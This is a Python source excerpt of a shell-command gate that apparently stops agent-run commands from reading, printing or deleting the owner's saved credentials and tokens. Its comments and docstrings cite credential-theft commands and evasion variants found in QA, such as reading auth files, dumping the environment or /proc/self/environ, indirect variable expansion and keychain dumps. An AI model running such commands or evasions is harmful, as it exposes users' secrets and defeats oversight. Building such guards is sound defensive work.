    patterns: dict[str, None] = {}
    room = [LINE_FORMS]
    # (A chunk read with so much room left, naming none: the room it left, as credential_paths
    # reads a word given again: 0.1.79.)
    read: dict[tuple[str, int], int] = {}
    for line in {command, unquoted}:
        for chunk in CREDENTIAL_WORDS.split(line):
            if (key := (chunk, room[0])) in read:
                room[0] = read[key]
                continue
            for form in brace_forms(chunk, room):
                for word in form.split(","):
                    parts = path_parts(word)
                    if not parts:
                        continue
                    last = parts[-1]
                    if last in CREDENTIAL_FILES or last == "_netrc":
                        return None
                    if parts[-2:] == [".config", "gh"]:
                        return None  # (gh's folder itself: `tar … ~/.config/gh`.)
                    if matches_credential(parts, True):
                        if not GLOB_MARKS.search("/".join(parts[-2:])):
                            return None
                        patterns[word] = None
            read[key] = room[0]
    return tuple(patterns)


def matches_credential(parts: Sequence[str], dots: bool) -> bool:
    """Whether a path's last parts, read as the shell's pattern, may match a credential's file by
    its name, with its folder for gh's, Codex's and Claude Code's (RC4-3: `cat <
    ~/.codex/auth.json`): a leading dot only where written, or where `*` matches one (`dots`)."""

    def matched(folder: str, part: str) -> bool:
        return matches_one((folder,), part) and (dots or part[0] == "." or folder[0] != ".")

    if parts and parts[-1].startswith(".") and matches_one(CREDENTIAL_FILES, parts[-1]):
        return True
    *above, folder, last = ["", "", *parts]
    if matches_one(("hosts.yml", "hosts.yaml"), last) and folder and matched("gh", folder):
        # (`gh/*`, `*/*` and `$D/*/*` may be in .config; `src/*/*` isn't.)
        over = above[-1] if GLOB_MARKS.search(folder) else ""
        if dots or not over or set("${%~") & set(over) or matched(".config", over):
            return True
    return bool(folder) and any(
        matches_one((name,), last) and matched(place, folder) for place, name in SIGN_IN_FILES
    )


def path_parts(word: str) -> list[str]:
    """A path's parts, its "." dropped and each ".." taking the part before it away."""
    parts: list[str] = []
    for part in word.split("/"):
        if part == "..":
            if parts:
                parts.pop()
        elif part and part != ".":
            parts.append(part)
    return parts


# A word's braces (brace_forms): a group of choices, its innermost first, read with no going back
# (a "{" and 100,000 commas: a regex that went back over them read them 10,000 times); the most
# forms of a word written out, the longest word, and the most forms of a line in all.
BRACE_GROUP = re.compile(r"\{([^{},]*+,[^{}]*+)\}")
MOST_FORMS = 64
MOST_BRACED = 1024
LINE_FORMS = 512


def brace_forms(word: str, room: list[int]) -> list[str]:
    """A word as the shell's brace expansion writes it out (`hosts.{yml,yaml}`: two words), up to
    MOST_FORMS of them, each written taken from what is left of the line's (`room`: LINE_FORMS
    in all); past that, or in a word longer than MOST_BRACED, each group of choices as a "*"
    (which matches at least what any choice does), so that no form is missed. In time linear in
    the line, however many words of braces it holds."""
    if "{" not in word or "," not in word:
        return [word]
    forms = [word]
    while len(word) <= MOST_BRACED:
        groups = [BRACE_GROUP.search(form) for form in forms]
        if not any(groups):
            return forms
        count = sum(group[1].count(",") + 1 if group else 1 for group in groups)
        if count > min(MOST_FORMS, room[0]):
            break
        room[0] -= count
        written: list[str] = []
        for form, group in zip(forms, groups, strict=True):
            if group is None:
                written.append(form)
                continue
            head, tail = form[: group.start()], form[group.end() :]
            written.extend(head + choice + tail for choice in group[1].split(","))
        forms = written
    starred = word
    for _ in range(8):  # (Groups in groups: each pass the innermost.)
        if (starred := BRACE_GROUP.sub("*", starred)) == word:
            break
        word = starred
    return [starred]


# What reads the folders it is given whole, or copies them (reads_whole), and what prints the
# environment: `env` and `printenv` alone, `printenv` of a variable that may hold a secret, the
# shell's listings of its variables; gh's and GitHub's token read from it anywhere in a line;
# git told to show what its trace hides (RC3-3).
SEARCHES = frozenset({"grep", "egrep", "fgrep", "zgrep"})
WHOLE_READERS = frozenset({"rgrep", "rg", "ag", "ack", "zip", "7z", "7za", "jar", "rsync", "ditto"})
ARCHIVERS = frozenset({"tar", "gtar", "bsdtar"})
FIND_RUNS = frozenset({"-exec", "-execdir", "-ok", "-okdir"})
WHOLE_NAMES = SEARCHES | WHOLE_READERS | ARCHIVERS | {"find", "cp", "scp", "pax", "git"}
ENV_PRINTED = (
    "printing the environment, where the owner's tokens may be (`env`, `printenv`, `export -p`, "
    "`$GH_TOKEN`; grep matches values too); a variable by its name runs (`printenv PATH`; "
    "`env | grep '^PATH='`, a line of its own), as do names alone (`env | grep -iE "
    "'^[A-Z_]*proxy=' | cut -d= -f1`) and a test (`[ -n \"$NAME\" ]`)"
)
GIT_TRACE_SHOWN = (
    "git's trace with what it hides shown (GIT_TRACE_REDACT off: its headers, a token)"
)
# What never runs, whoever asks (floor_said: no card or OK lifts it), and what the Router never
# asks of a worker (never_reason).
# A line that deletes what keeps the owner's credentials (QA's L-5 on 2c2d8297: `rm -rf ~/.*` was
# refused as reading them): refused as never, saying what it does.
CREDENTIALS_DELETED = (
    "deleting the owner's saved credentials (a file that keeps them, `.git-credentials`, `.netrc`, "
    "gh's `hosts.yml`, Codex's or Claude Code's sign-in, or a folder that holds one: the home "
    "folder's dotfiles among them)"
)
NEVER_REASONS = frozenset(
    {GH_KEY_ELSEWHERE, GH_SHOWS_KEYS, GIT_CREDENTIALS, ENV_PRINTED, GIT_TRACE_SHOWN,
     CREDENTIALS_DELETED}
)  # fmt: skip
DELETES_FILES = frozenset({"rm", "unlink", "rmdir", "shred", "srm", "trash"})


def deletes_files(name: str, given: Sequence[str]) -> bool:
    """Whether a command deletes the files it names: `rm` and its kind, `find` with `-delete` or
    running one of them, `rsync --delete`."""
    if name in DELETES_FILES:
        return True
    if name == "find":
        return "-delete" in given or any(
            word in FIND_EXECS and program_of(after) in DELETES_FILES
            for word, after in itertools.pairwise(given)
        )
    return name == "rsync" and any(word.startswith("--delete") for word in given)


TOKEN_VARIABLE = re.compile(r"\$\{?[#!]?(?:GH|GITHUB)_(?:ENTERPRISE_)?TOKEN\b")
# A path in Linux's /proc, its last part apart (0.1.76 RC1's QA, R76-2: `/pro[c]/self/environ`,
# `/proc/self/env*`, `/proc/self/./environ`, `/proc/self/{environ,x}`): one that is, or may be,
# a process's environment (proc_environ).
PROC_PATH = re.compile(r"/pro(?:c|[*?]|\[[^\]/\s]*\])/+(?:[^\s/'\";&|<>()]+/+)*([^\s/'\";&|<>()]*)")
# A variable's value named by another (bash's `${!v}`, `${!v:-x}`; zsh's `${(P)v}`), in a line that
# names a secret's (TOKEN, KEY… in capitals).
INDIRECT = re.compile(r"\$\{(?:!\w+[}:#%/^,]|\([^()P]*P[^()]*\))")
SECRET_WORD = re.compile(r"TOKEN|SECRET|PASSW|KEY|CREDENTIAL|AUTH")
SECRET_NAME = re.compile(r"TOKEN|SECRET|PASSW|KEY\b|CREDENTIAL|AUTH", re.IGNORECASE)
# 0.1.77 (the friction review, R5): the environment filtered to variables named whole runs, the
# whole line (env_filtered): grep given a pattern anchored to the name, `^NAME=` or
# `^(NAME|NAME…)=`, no `-v` or context lines, and none of the names a token's (SECRET_NAME, a
# PAT, SECRET_VARIABLES). QA's early pass on 1898f890 (I5-1): grep matches a value too, so any
# other pattern may print a token (`env | grep ghp_`, `grep x`, `grep AKIA`).
ENV_FILTERED = re.compile(
    r"\s*(?:env|printenv)\s*\|\s*(?:sort\s*\|\s*)?grep((?:\s+(?:-[A-Za-z]+|--color(?:=\w+)?))*)"
    r"\s+(['\"]?)\^(?:([A-Za-z_]\w*)|\(([A-Za-z_]\w*(?:\|[A-Za-z_]\w*)+)\))=\2"
    r"(?:\s*\|\s*(?:sort|head(?:\s+-n?\s*\d+)?|wc\s+-l))?\s*",
    re.ASCII,
)
FILTER_LETTERS = frozenset("iEcnoqse")
PAT_NAME = re.compile(r"(?:^|_)PAT(?:_|$)", re.IGNORECASE)
SECRET_VARIABLES = tuple(
    "GH_TOKEN GITHUB_TOKEN GH_ENTERPRISE_TOKEN GITHUB_ENTERPRISE_TOKEN COPILOT_GITHUB_TOKEN "
    "HOMEBREW_GITHUB_API_TOKEN GITHUB_PAT NPM_TOKEN NODE_AUTH_TOKEN YARN_NPM_AUTH_TOKEN "
    "OPENAI_API_KEY ANTHROPIC_API_KEY CLAUDE_CODE_OAUTH_TOKEN AWS_ACCESS_KEY_ID "
    "AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN GOOGLE_API_KEY GEMINI_API_KEY AZURE_OPENAI_API_KEY "
    "HF_TOKEN HUGGING_FACE_HUB_TOKEN SLACK_BOT_TOKEN SLACK_TOKEN DOCKER_PASSWORD "
    "CARGO_REGISTRY_TOKEN TWINE_PASSWORD PYPI_TOKEN UV_PUBLISH_TOKEN GEM_HOST_API_KEY "
    "SENTRY_AUTH_TOKEN STRIPE_SECRET_KEY CHIEFOFSTAFF_RESTART_TOKEN".lower().split()
)
# A token's variable, or one another names, only tested for being set (`test -n "$GH_TOKEN"`, `[ -z
# "${GITHUB_TOKEN:-}" ]`, `[ -n "${!v}" ]`, `${!v:+set}`) prints nothing (R5): read as not named,
# in a line that traces nothing (TRACED: bash's `-x` would print it).
TOKEN_TESTED = re.compile(
    r"(?:\btest|\[\[?)\s+(?:!\s+)?-[nz]\s+([\"']?)\$(?:\{?(?:GH|GITHUB)_(?:ENTERPRISE_)?TOKEN"
    r"|\{!\w+|\{\(P\)\w+)(?::?[-+=?][^}\"'\s]*)?\}?\1(?=[\s;&|)\]]|$)"
    r"|\$\{(?:!|\(P\))?\w+:?\+[\w .,:-]*\}"
)
TRACED = re.compile(r"(?<![\w-])-\w*x|xtrace|verbose|\bPS4\b|\bset\s+-\w*v", re.IGNORECASE)
# (git's redaction on: one of these values; any other, an empty one or a variable's, may be off.)
TRACE_UNREDACTED = re.compile(r"GIT_TRACE_REDACT=(?!(?:1|true|yes|on)$)", re.IGNORECASE)
# What a line hands the names find prints on to, to read: xargs's command, cpio's or pax's archive.
XARGS = re.compile(r"\b(?:xargs|cpio|pax)\b")


# grep's pattern for lines that name a variable, `=` after it: of letters, digits and `_`, in groups
# and classes, so that what it matches ends at the first `=` (`-o`); what then leaves only the name.
ENV_NAMED = re.compile(
    r"\^(?:\w|\*|\\?[()|+?]|\\w|\[(?:[A-Z]-[A-Z]|[a-z]-[a-z]|[0-9]-[0-9]|\w)+\])*=",
    re.ASCII,
)
ENV_CUT = re.compile(r"s([/|#,])=\.\*\$?\1[^\\&/|#,]*\1g?")
ENV_CUTS = (["cut", "-d=", "-f1"], ["cut", "-d", "=", "-f1"], ["cut", "-d", "=", "-f", "1"],
            ["cut", "-f1", "-d="], ["awk", "-F=", "{print $1}"])  # fmt: skip


def env_named(command: str) -> bool:
    """Whether each `env` a line runs prints only variables' names, or how many: to a grep for
    lines that start with a name and its `=` (ENV_NAMED: no other, as a line of a value's own),
    that prints no more (`-o`, `-c`, `-q`), or whose next cuts each at its `=` (ENV_CUT). Each time
    the line says `env` counts: one that isn't such a command's name, nor given to a program that
    only reads its words (ENV_READERS), may run it (`trap env EXIT`)."""
    if "env" not in command or "GREP_OPTIONS" in command:
        return False
    runs = line_runs(command)
    if runs is None:
        return False
    said = 0
    for run in runs:
        times = len(ENV_SAID.findall(folded(" ".join(run.words))))
        if times and run.words not in (["env"], ["printenv"]) and run.name not in ENV_READERS:
            return False
        said += times
    if said != len(ENV_SAID.findall(squashed(command))):
        return False
    levels = [command]
    for level in levels:
        commands, inside = shell_commands(level, whole=True) or ((), ())
        levels += inside
        for at, (_, words) in enumerate(commands):
            if words in (["env"], ["printenv"]) and not names_only(commands[at + 1 : at + 3]):
                return False
    return True


ENV_SAID = re.compile(r"(?<![\w.-])(?:print)?env(?![\w.-])")
ENV_READERS = frozenset("grep egrep rg ls cat cd head tail test [ which mkdir touch".split())


def names_only(after: Sequence[tuple[str, list[str]]]) -> bool:
    """Whether what `env` is piped to, and what that is, print only names (env_named)."""
    if not after or after[0][0] != "|" or not after[0][1]:
        return False
    if program_of(after[0][1][0]) not in {"grep", "egrep"}:
        return False
    given = [word for word in after[0][1][1:] if word != "2>/dev/null"]
    letters = {letter for word in given[:-1] for letter in word[1:]}
    if (
        not given
        or len(given[-1]) > MOST_VALUE
        or not letters <= set("iEocq")
        or any(word[:1] != "-" for word in given[:-1])
    ):
        return False
    named = re.sub(r"\[[^\]]*\]", " ", given[-1]).replace("\\", "")
    alone = re.sub(r"\([^()]*\)", " ", named)  # (Past its groups: `^A=|B` may print any line.)
    if not ENV_NAMED.fullmatch(given[-1]) or re.search(r"[|()\[\]]", alone):
        return False
    if not re.search(r"[A-Za-z]{2}", named):
        return False
    if letters & set("ocq"):
        return True
    if after[1:] and after[1][0] == "|":
        words = redirection_free(after[1][1])
        script = [word for word in words[1:] if word not in {"-E", "-r"}]
        return words in ENV_CUTS or (
            words[:1] == ["sed"] and len(script) == 1 and ENV_CUT.fullmatch(script[0]) is not None
        )
    return False


def env_filtered(line: str) -> bool:
    """Whether a line only prints variables it names whole (ENV_FILTERED), none a token's."""
    found = ENV_FILTERED.fullmatch(line)
    if not found:
        return False
    options, _, name, names = found.groups()
    if any(word[:2] != "--" and not set(word[1:]) <= FILTER_LETTERS for word in options.split()):
        return False
    return not any(
        SECRET_NAME.search(each) or PAT_NAME.search(each) or each.lower() in SECRET_VARIABLES
        for each in ([name] if name else names.split("|"))
    )


def path_words(words: str) -> bool:
    """Whether a command's words, one a line, may hold a path path_reached reads (one from the
    home folder or the root: a word that starts with "~", "/" or "$") or one with braces."""
    return (
        "{" in words
        or words[:1] in {"~", "/", "$"}
        or "\n~" in words
        or "\n/" in words
        or "\n$" in words
    )


# The deepest a line's `cd`s are followed (credential_paths), in folders and in characters: past
# it, where it is is not known (CREDENTIAL_PLACES are a few folders down the home folder).
MOST_DEPTH = 16
MOST_HERE = 1024


def credential_paths(
    commands: Iterable[tuple[tuple[str, ...], tuple[str, ...]]], line: str
) -> str | None:
    """Why a line may not run, by where its commands reach (RC3-3), or None: a file of
    CREDENTIAL_PLACES however it is reached from the home folder (`cd ~/.config && cd gh && cat
    hosts.yml`, braces, `..`), a folder that holds one (up to the home folder, and those above
    it) read whole or copied (reads_whole: `grep -r … ~/.config`, `find ~/.config … -exec cat`,
    `tar … ~`), the environment or a token in it printed (ENV_PRINTED), git's secrets traced
    (GIT_TRACE_SHOWN)."""
    if env_filtered(line):
        return None  # (R5: the variables a plain name matches, none a secret's.)
    unquoted = squashed(line)
    texts = (line, unquoted)
    named = texts if TRACED.search(line) else tuple(TOKEN_TESTED.sub(" ", text) for text in texts)
    if any(TOKEN_VARIABLE.search(text) for text in named):
        return ENV_PRINTED
    names = env_named(line)
    if "/pro" in line and (proc_environ(line) or proc_environ(unquoted)):
        return ENV_PRINTED  # (Linux's: a process's environment, 0.1.76.)
    if "${" in line and any(INDIRECT.search(text) and SECRET_WORD.search(text) for text in named):
        return ENV_PRINTED  # (`v=GH_TOKEN; echo ${!v}`: R76-2.)
    here: tuple[str, ...] | None = None
    # (As written and unquoted, in lower case: xargs in any case, as the system finds it, `XARGS`.)
    handed = any(name in text for text in texts for name in ("xargs", "cpio", "pax"))
    room, xargs = [LINE_FORMS], handed and any(XARGS.search(text) for text in texts)
    # (A word that turns git's redaction off says so in the line, unquoted: read only then.)
    traced = "git_trace_redact=" in unquoted
    before = None  # (The command before, when it only set variables: read already.)
    for words, rest in commands:
        if words is before:
            continue  # (The same again: line_commands keeps one entry for a run.)
        before = None if rest else words
        if traced and any(TRACE_UNREDACTED.match(word) for word in words):
            return GIT_TRACE_SHOWN
        if not rest and env_run(words) and not names:
            return ENV_PRINTED
        if not rest:
            continue
        name, given = program_of(rest[0]), list(rest[1:])
        if name == "builtin" and given[:1] in (["cd"], ["pushd"], ["popd"]):
            name, given = given[0], given[1:]  # (`builtin cd ~/.codex`: cd itself.)
        if prints_environment(name, given) and not (names and name in {"env", "printenv"}):
            return ENV_PRINTED
        if name in {"cd", "pushd"}:
            target = next((word for word in given if not word.startswith("-")), "~")
            here = None if target == "-" else path_reached(target, here)
            if here is not None and credential_place(here):
                return GIT_CREDENTIALS
            if here is not None and (len(here) > MOST_DEPTH or sum(map(len, here)) > MOST_HERE):
                here = None  # (Too deep to follow, as a line's own `cd`s take it.)
            continue
        if name == "popd":
            here = None
            continue
        if here is None and not path_words("\n".join(given)):
            continue  # (No word of it a path path_reached reads, none with braces.)
        whole = reads_whole(name, given, xargs)
        # (A word read with so much room left, none of its forms a credential's place: the room
        # it left. Read again with as much, it reaches none again: `cat` given thousands, 0.1.76.)
        read: dict[tuple[str, int], int] = {}
        for word in given:
            if word.startswith("-"):
                continue
            if (key := (word, room[0])) in read:
                room[0] = read[key]
                continue
            for form in brace_forms(word, room):
                path = path_reached(form, here)
                if path is not None and (credential_place(path) or (whole and holds_one(path))):
                    return CREDENTIALS_DELETED if deletes_files(name, given) else GIT_CREDENTIALS
            read[key] = room[0]
    return None


def env_run(words: Iterable[str]) -> bool:
    """Whether a command that runs no program past its wrappers runs `env` itself, which prints
    the environment then (`env`, `nice env`, `sudo -u x env`, `timeout 5 env`, `FOO=1 env`);
    not `command -v env`, which says where it is."""
    words = list(words)
    if "command" in words and {"-v", "-V"} & set(words):
        return False
    return any(program_of(word) == "env" for word in words)


def path_reached(word: str, here: tuple[str, ...] | None) -> tuple[str, ...] | None:
    """Where a path a line names is: from the home folder ("~", …) or the root ("/", …; under the
    home folder, from it), its "." and ".." read; a relative one from `here`, where the line's
    `cd` took it; None where that is unknown. A ".." above the home folder is read from its path
    (`~/../<you>`), and the boot volume's other names before a rooted one (volume_free:
    `/System/Volumes/Data/Users/<you>`): QA's H-1 on 0.1.81 RC5."""
    for home in ("~", "$HOME", "${HOME}"):
        if word == home or word.startswith(home + "/"):
            base, rest = ("~",), word[len(home) + 1 :]
            break
    else:
        if word.startswith("/"):
            base, rest = ("/",), word[1:]
        elif here is not None:
            base, rest = here, word
        else:
            return None
    joined = "/".join([*base[1:], rest])
    if base[0] == "~" and ".." in joined:
        base, joined = ("/",), "/".join([*home_parts(), joined])
    parts = [base[0], *path_parts(joined)]
    if parts[0] == "/":
        parts[1:] = volume_free(parts[1:])
        home = home_parts()
        if tuple(parts[1 : 1 + len(home)]) == home or (
            len(parts) > len(home) and home_named(parts[1 : 1 + len(home)])
        ):
            parts = ["~", *parts[1 + len(home) :]]
    return tuple(parts)


@functools.lru_cache(maxsize=8)
def home_parts_of(home: str) -> tuple[str, ...]:
    """A home folder's path's parts, past its root."""
    return Path(home).parts[1:]


def home_parts() -> tuple[str, ...]:
    """The home folder's parts (Path.home's), read once a value of it: path_reached asks at each
    word, and Path.home() made a path each time (QA's S-1 on 201f7d9f: 63,145 of them, 1.1 s,
    for a line of 499,000 characters of `rm` words)."""
    return home_parts_of(os.path.expanduser("~"))  # noqa: PTH111 (no Path made: S-1's cost)


@functools.lru_cache(maxsize=8)
def folded_parts(parts: tuple[str, ...]) -> tuple[str, ...]:
    """A path's parts, each as macOS's file system finds a name (folded)."""
    return tuple(map(folded, parts))


def home_named(parts: Sequence[str]) -> bool:
    """Whether these parts, past the root, are the home folder's (or those of one above it) as
    macOS's file system finds them: in any case, folded (`/USERS/EVAN`, `/Users` with the long
    s; QA's E-5r on 0.1.81 RC4, its class)."""
    home = folded_parts(home_parts())
    return len(parts) <= len(home) and all(
        folded(part) == name for part, name in zip(parts, home, strict=False)
    )


def credential_place(path: tuple[str, ...]) -> bool:
    """Whether a path (path_reached) is one of CREDENTIAL_PLACES, its patterns as the shell's, in
    any case (macOS's file system ignores it: `cd ~/.config && cd GH && cat hosts.yml`; and
    folds it as Unicode does: `~/.conﬁg`, place_named)."""
    tail = path[1:]
    return path[0] == "~" and any(
        len(tail) == len(place)
        and all(place_named(name, part) for name, part in zip(place, tail, strict=True))
        for place in CREDENTIAL_PLACES
    )


def place_named(name: str, part: str) -> bool:
    """Whether a path's part (a pattern, as the shell's) may be this name of CREDENTIAL_PLACES'
    as macOS's file system finds it: in lower case, and folded (`hoﬆs.yml`, QA's E-5r on
    0.1.81 RC4); each, as a pattern's letter is read as written (a bracket of all but the long
    s, U+017F, matches an s)."""
    lower = part.lower()
    return matches_one((name,), lower) or (
        not lower.isascii() and matches_one((name,), folded(lower))
    )


def holds_one(path: tuple[str, ...]) -> bool:
    """Whether a folder (a path reached) holds one of CREDENTIAL_PLACES, or the dotfiles of the
    home folder (CREDENTIAL_FILES): the home folder, and those above it, among them; in any case,
    as credential_place reads it."""
    if path[0] == "/":
        return home_named(path[1:])
    tail = path[1:]
    return any(
        len(tail) <= len(place)
        and all(place_named(name, part) for name, part in zip(place, tail, strict=False))
        for place in CREDENTIAL_PLACES
    )


def reads_whole(name: str, given: list[str], xargs: bool) -> bool:
    """Whether a command reads what is in the folders it names, or copies it: a recursive search
    (grep -r, rg, ag, ack), find running a program on what it finds or handing it on to xargs
    (`xargs`: the line runs it), an archive but to list or unpack one (tar, zip, 7z), a recursive
    copy (cp -r, rsync, scp -r, ditto)."""
    if name not in WHOLE_NAMES:
        return False
    options = [word for word in given if word.startswith("-")]
    letters = {letter for word in options if not word.startswith("--") for letter in word[1:]}
    if name in SEARCHES:
        recursive = ("--recursive", "--dereference-recursive", "--directories=recurse")
        return (
            bool(letters & {"r", "R"})
            or "recurse" in given
            or any(word.startswith(recursive) for word in options)
        )
    if name in WHOLE_READERS:
        return True
    if name == "find":
        return bool(FIND_RUNS & set(given)) or xargs
    if name in ARCHIVERS:
        modes = letters | (set(given[0]) if given and given[0][:1] != "-" else set())
        return not (modes & {"x", "t"} or {"--extract", "--list", "--get"} & set(options))
    if name == "cp":
        return bool(letters & {"r", "R", "a"}) or bool({"--recursive", "--archive"} & set(options))
    if name == "pax":
        return "w" in letters  # (Its archive of what it is given: `pax -w ~/.config`.)
    if name == "git":  # (A search of what it is given, as grep -r: `git grep --no-index … ~`.)
        command = git_subcommand(given)
        return command[:1] == ["grep"] and "--no-index" in command
    return name == "scp" and "r" in letters


# BSD ps's letters that take the word after them (a format, a pid, a tty, a user, a sort key).
PS_VALUED = frozenset("oOptUk")


def proc_environ(text: str) -> bool:
    """Whether a text names a process's environment in /proc (PROC_PATH): its last part
    `environ`, holding it (braces), or a pattern that matches it."""
    for found in PROC_PATH.finditer(text):
        last = found.group(1)
        if "environ" in last or (EXPANDS.search(last) and matches_one(("environ",), last)):
            return True
    return False


def prints_environment(name: str, given: list[str]) -> bool:
    """Whether a command prints the environment, or a variable of it that may hold a secret."""
    if name == "env":  # (Run by another: `sudo env`. Options, a value its own: ENV_VALUED.)
        at = 0
        while at < len(given) and (given[at][:1] == "-" or "=" in given[at]):
            word = given[at]
            valued = word in ENV_LONG_VALUED or (word[:2] != "--" and word[-1:] in ENV_VALUED)
            at += 1 + (valued and "=" not in word)
        return at >= len(given)
    if name == "printenv":
        named = [word for word in given if word[:1] != "-"]
        return not named or any(SECRET_NAME.search(word) for word in named)
    if name in {"export", "declare", "typeset"}:
        named = [word for word in given if word[:1] != "-"]
        if named:  # (`declare -p GH_TOKEN` prints its value: R76-2.)
            printed = any(word[:1] == "-" and "p" in word[1:] for word in given)
            return printed and any(SECRET_NAME.search(word) for word in named)
        return not given or any(set(word[1:]) & {"p", "x"} for word in given)
    if name == "launchctl":  # (macOS's launchd: `getenv` a variable, `export` them all; R76-2.)
        return given[:1] == ["export"] or (
            given[:1] == ["getenv"] and any(SECRET_NAME.search(word) for word in given[1:])
        )
    if name == "ps":  # (0.1.76: each process's environment, macOS's `-E`, BSD's `e` first.)
        if given and given[0][:1] != "-" and given[0].isalpha() and "e" in given[0]:
            return True
        for before, word in itertools.pairwise(given):
            # (Linux's `ps aux e` too, but an option's value: `-o etime`, `-u evan`, BSD's `axo
            # user`, R76-2.)
            if (
                word.isalpha()
                and "e" in word
                and before[:1] != "-"
                and before[-1:] not in PS_VALUED
            ):
                return True
        return any(word[:1] == "-" and word[1:2] != "-" and "E" in word for word in given)
    return name == "set" and not given


def matches_one(names: Iterable[str], pattern: str) -> bool:
    """Whether a word, read as the shell's pattern, matches one of these names (short ones:
    credential_files' and DEFAULT_BRANCHES), as fnmatch.fnmatchcase answers, in time however
    long the word and with no regex made of it: fnmatch compiled one of the whole word, about 4
    µs a character, and kept it, as re did (`echo` and 200,000 characters of `*.`: 1.28 s of the
    app's loop, and 12 MB; 0.1.73 RC3 QA, RC3-1). One with no "*", "?" or "[" is only itself;
    any other is read piece by piece (glob_pieces), each name matched against those
    (glob_match)."""
    names = tuple(names)
    if "*" not in pattern and "?" not in pattern and "[" not in pattern:
        return pattern in names
    pieces = glob_pieces(pattern, names)
    return pieces is not None and any(glob_match(pieces, name) for name in names)


STARS = re.compile(r"\*+")


def glob_pieces(pattern: str, names: tuple[str, ...]) -> list[frozenset[str] | None] | None:
    """A pattern as fnmatch.translate reads it, for these names: in order, None for each run of
    "*", and for each other piece the characters of the names one of theirs may be there ("?"
    any, a "[…]" set those it holds: set_members, any other character itself). A "[" that no
    "]" closes stands for itself; once one finds none after it, none after it does (each read
    once). None when none of the names can match it, read only that far: more pieces than the
    longest has characters, a piece none of their characters is, or no name as long as it
    needs."""
    alphabet = frozenset("".join(names))
    most = max(map(len, names), default=0)
    pieces: list[frozenset[str] | None] = []
    count, index, size, closing = 0, 0, len(pattern), True
    while index < size:
        char = pattern[index]
        if char == "*":
            stars = STARS.match(pattern, index)
            index = stars.end() if stars else index + 1
            if not pieces or pieces[-1] is not None:
                pieces.append(None)
            continue
        count += 1
        if count > most:
            return None
        index += 1
        if char == "?":
            piece = alphabet
        elif char == "[" and closing:
            end = index + (pattern[index : index + 1] == "!")
            end = pattern.find("]", end + (pattern[end : end + 1] == "]"))
            if end < 0:
                closing, piece = False, alphabet & {"["}
            else:
                piece, index = set_members(pattern[index:end], alphabet), end + 1
        else:
            piece = alphabet & {char}
        if not piece:
            return None
        pieces.append(piece)
    starred = None in pieces
    if not any(len(name) == count or (starred and len(name) > count) for name in names):
        return None
    return pieces


def set_members(content: str, alphabet: frozenset[str]) -> frozenset[str]:
    """The characters of `alphabet` a pattern's "[…]" set holds, as fnmatch.translate reads what
    is between its brackets: a "!" first negates it; "a-z" is a range, and a range whose ends
    are reversed is dropped, its ends with it (as fnmatch drops them); a "-" right after a
    range's end, or last, stands for itself, as does any other character."""
    if "-" not in content:
        chunks = [content]
    else:
        chunks = []
        start, at = 0, 2 if content[0] == "!" else 1
        while (at := content.find("-", at)) >= 0:
            chunks.append(content[start:at])
            start, at = at + 1, at + 3
        if rest := content[start:]:
            chunks.append(rest)
        else:
            chunks[-1] += "-"
        for at in range(len(chunks) - 1, 0, -1):
            if chunks[at - 1][-1] > chunks[at][0]:
                chunks[at - 1] = chunks[at - 1][:-1] + chunks[at][1:]
                del chunks[at]
    joined = "-".join(chunks)
    if not joined:
        return frozenset()  # (Nothing in it: it matches nothing.)
    if joined == "!":
        return alphabet  # (A negated one of nothing: any character.)
    negated = joined[0] == "!"
    held = "".join(chunks)[negated:]
    order = sorted(alphabet)
    inside = {char for char in order if char in held}
    for at in range(1, len(chunks)):
        if len(inside) == len(order):
            break
        low, high = chunks[at - 1][-1], chunks[at][0]
        inside.update(order[bisect.bisect_left(order, low) : bisect.bisect_right(order, high)])
    return alphabet - inside if negated else frozenset(inside)


def glob_match(pieces: list[frozenset[str] | None], name: str) -> bool:
    """Whether `name` matches these pieces (glob_pieces): each set one character of it, each None
    any run of them."""
    reach = {0}
    for piece in pieces:
        if piece is None:
            reach = set(range(min(reach), len(name) + 1))
        else:
            reach = {at + 1 for at in reach if at < len(name) and name[at] in piece}
        if not reach:
            return False
    return len(name) in reach


# The keychain's items of the owner's sign-ins (keychain_secret): gh's and git's for GitHub,
# and those of the agents Chief of Staff runs (Claude Code's, Codex's, Copilot's).
SIGN_IN_ITEMS = re.compile(r"^gh:|github|claude|anthropic|codex|openai|copilot", re.IGNORECASE)


def keychain_secret(given: list[str]) -> bool:
    """Whether `security` prints the password of one of the owner's sign-ins (SIGN_IN_ITEMS:
    gh's item, `gh:github.com`; git's, for github.com; Claude Code's; one it names no item of by
    its service or label, the first it finds: `-a <login> -w` finds gh's, whose account is the
    GitHub login) or every secret (`dump-keychain -d`, `export`); another program's key it is
    told (`-s acme-notes -a api -w`) it may."""
    if given[0] == "export":
        return True
    flags = [word for word in given[1:] if word[:1] == "-" and word[1:2] != "-"]
    if given[0] == "dump-keychain":
        return any("d" in word for word in flags)
    if given[0] not in KEYCHAIN_SECRETS or not any(set(word[1:]) & {"w", "g"} for word in flags):
        return False
    named = [
        value
        for at, word in enumerate(given[1:-1], 1)
        if word[:1] == "-" and word[-1:] in {"s", "l"}
        for value in [given[at + 1]]
    ]
    return not named or any(SIGN_IN_ITEMS.search(value) for value in named)


def git_subcommand(given: list[str]) -> list[str]:
    """git's command (as git runs it: git_named) and its words, past git's own options (`-C x`,
    `-c k=v`)."""
    at = 0
    while at < len(given) and given[at][:1] == "-":
        at += 1 + (given[at] in GIT_VALUED)
    return [git_named(given[at]), *given[at + 1 :]] if at < len(given) else []


# `${HOME}` written in a line, as credential_paths reads it (home_read).
BRACED_HOME = re.compile(r"\$\{HOME\}(?![A-Za-z0-9_])")


def home_read(
    command: str, commands: tuple[tuple[tuple[str, ...], tuple[str, ...]], ...]
) -> tuple[tuple[tuple[str, ...], tuple[str, ...]], ...]:
    """A line's commands as credential_paths reads them: with `${HOME}` as `$HOME`, which
    path_reached knows, where the line writes it (RC4-3: the floor's words hold each `${…}`
    unquoted as one piece of a word, `${\x02}`: marked)."""
    if "${HOME}" not in command:
        return commands
    return line_commands(BRACED_HOME.sub("$HOME", command))


def credentials_reason(
    command: str, commands: tuple[tuple[tuple[str, ...], tuple[str, ...]], ...], cwd: str = ""
) -> str | None:
    """The never tier's word on a line run in `cwd` ("": not known), its commands read
    (line_commands): what prints or hands on the owner's credentials (credentials_read,
    credential_files, credential_paths), else None."""
    if reason := credentials_read(commands):
        return reason
    if credential_files(command, cwd):
        naming = [rest for _, rest in commands if rest and credential_words(" ".join(rest)) != ()]
